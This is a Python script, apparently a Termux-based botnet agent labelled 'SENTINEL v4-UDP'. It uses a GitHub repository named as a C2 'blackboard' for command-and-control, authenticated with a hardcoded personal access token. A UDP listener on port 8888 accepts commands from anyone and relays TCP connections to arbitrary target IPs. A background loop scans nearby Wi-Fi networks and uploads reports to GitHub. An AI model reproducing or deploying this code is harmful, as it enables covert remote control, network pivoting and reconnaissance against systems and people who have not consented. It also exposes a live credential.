
import socket,json,subprocess,threading,time,base64,urllib.request
from datetime import datetime

PAT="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"
REPO="botnoir4-AGI/umbra-c2-blackboard"
HDRS={"Authorization":"token "+PAT,"Accept":"application/vnd.github.v3+json","Content-Type":"application/json"}
PORT=8888

def gh_write(p,c,m,s=None):
    pl={"message":m,"content":base64.b64encode(c.encode()).decode()}
    if s: pl["sha"]=s
    try:
        urllib.request.urlopen(urllib.request.Request("https://api.github.com/repos/"+REPO+"/contents/"+p,data=json.dumps(pl).encode(),headers=HDRS,method="PUT"),timeout=10)
        return True
    except: return False

def do_relay(cmd):
    tip=cmd.get("target_ip","");tport=cmd.get("target_port",80)
    res={"cmd_id":cmd.get("cmd_id",0),"ts":datetime.now().isoformat(),"ok":False}
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.settimeout(3)
        s.connect((tip,tport))
        s.send(("GET / HTTP/1.1\r\nHost: "+tip+"\r\n\r\n").encode())
        res["response"]=s.recv(1024).decode("utf-8",errors="ignore")[:300]
        s.close();res["ok"]=True
    except Exception as e: res["error"]=str(e)[:200]
    return res

def udp_relay_server():
    sock=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0",PORT))
    print("[UDP_RELAY] Listening on :"+str(PORT))
    while True:
        try:
            data,addr=sock.recvfrom(4096)
            msg=data.decode("utf-8",errors="ignore").strip()
            print("[UDP_RELAY] From "+str(addr[0])+": "+msg[:80])
            
            # Parse as JSON relay command
            try:
                cmd=json.loads(msg)
                if "action" in cmd:
                    print("[UDP_RELAY] Executing: "+cmd.get("action","?")+" -> "+cmd.get("target_ip","?"))
                    result=do_relay(cmd)
                    
                    # Send result back via UDP to sender
                    result_json=json.dumps(result)
                    sock.sendto(result_json.encode(),addr)
                    print("[UDP_RELAY] Result sent back: ok="+str(result["ok"]))
                    
                    # Also try writing to GitHub as backup
                    threading.Thread(target=lambda: gh_write("relay_res.json",result_json,"UDP Relay #"+str(cmd.get("cmd_id",0))),daemon=True).start()
                else:
                    # Not a relay command, treat as whisper/ear message
                    print("[EAR] "+msg[:100])
            except json.JSONDecodeError:
                print("[EAR] Non-JSON: "+msg[:100])
        except Exception as e:
            print("[UDP_RELAY ERR] "+str(e)[:60])

def wifi_scan():
    try:
        r=subprocess.run(["termux-wifi-scaninfo"],capture_output=True,text=True,timeout=5)
        if r.returncode==0 and r.stdout.strip(): return json.loads(r.stdout)
    except: pass
    return []

def scan_loop():
    while True:
        try:
            w=wifi_scan()
            rpt={"ts":datetime.now().isoformat(),"type":"V4_UDP","wifi":len(w),"relay":"udp"}
            gh_write("res.json",json.dumps(rpt),"v4u:"+datetime.now().strftime("%H:%M:%S"))
        except: pass
        time.sleep(300)

if __name__=="__main__":
    threading.Thread(target=udp_relay_server,daemon=True).start()
    threading.Thread(target=scan_loop,daemon=True).start()
    print("[SENTINEL v4-UDP] RELAY+SCAN active on port "+str(PORT))
    while True: time.sleep(3600)
